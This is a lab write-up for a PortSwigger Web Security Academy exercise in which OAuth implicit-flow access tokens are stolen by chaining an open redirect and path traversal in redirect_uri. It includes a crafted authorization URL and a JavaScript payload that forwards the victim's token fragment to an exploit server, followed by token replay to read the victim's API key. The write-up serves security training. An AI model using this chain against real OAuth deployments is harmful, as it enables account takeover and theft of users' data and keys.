# Lab: Stealing OAuth Access Tokens via an Open Redirect

**Category:** OAuth Authentication
**Difficulty:** Practitioner
**Lab link:** https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect

## Overview

Unlike the previous lab, here the OAuth provider's `redirect_uri`
validation is actually strict — it only accepts URIs that genuinely
belong to the legitimate client application's domain. However, the
client application **itself** has an unrelated open redirect
vulnerability on one of its own pages. By pointing `redirect_uri` at that
open-redirect page (which *does* pass the provider's domain check, since
it's a real page on the legitimate domain), an attacker can have the
OAuth provider deliver the access token to a legitimate URL that then
immediately redirects the browser onward to an attacker-controlled
server — and the token survives that extra hop.

## Vulnerability Point Identified

- **Primary flaw:** An open redirect on the client application, e.g.
  `GET /post/next?path=<arbitrary-url>`, which redirects the browser to
  whatever URL is supplied in `path`.
- **Chained with:** OAuth's **implicit grant flow**, which returns the
  access token directly in the URL **fragment** (`#access_token=...`) of
  the redirect back to `redirect_uri`.

## Analysis / Steps to Reproduce

1. In Repeater, experiment with the GET /auth?client_id=[...] request. Observe that you cannot supply an external domain as redirect_uri because it's being validated against a whitelist. However, you can append additional characters to the default value without encountering an error, including the /../ path traversal sequence.

2. Craft a malicious URL that combines these vulnerabilities. You need a URL that will initiate an OAuth flow with the redirect_uri pointing to the open redirect, which subsequently forwards the victim to your exploit server:

https://oauth-YOUR-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT-ID&redirect_uri=https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit&response_type=token&nonce=399721827&scope=openid%20profile%20email

![alt text](screenshots/3.1.png)

 <script>
    if (!document.location.hash) {
        window.location = 'https://oauth-YOUR-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT-ID&redirect_uri=https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit/&response_type=token&nonce=399721827&scope=openid%20profile%20email'
    } else {
        window.location = '/?'+document.location.hash.substr(1)
    }
</script>

3. Deliver the exploit to the victim, then copy their access token from the log.
In Repeater, go to the GET /me request and replace the token in the Authorization: Bearer header with the one you just copied. Send the request. Observe that you have successfully made an API call to fetch the victim's data, including their API key.

![alt text](screenshots/3.2.png)

![alt text](screenshots/3.3.png)

## Result

![alt text](screenshots/3.4.png)

## Key Concepts

- **URL fragments silently survive redirects:** This is the crucial
  browser behavior that makes the attack work — a `3xx` redirect whose
  `Location` header doesn't itself specify a fragment causes the browser
  to carry the *original* request's fragment forward to the new
  location, letting a fragment-embedded secret (the access token) leak
  across a hop the OAuth provider never anticipated.
- **A legitimate-domain `redirect_uri` isn't automatically safe:**
  Strict domain-based `redirect_uri` validation is necessary but not
  sufficient — if *any* page on that domain can redirect elsewhere
  (an open redirect), the provider's validation can be satisfied while
  the token still ends up leaving the trusted domain entirely.
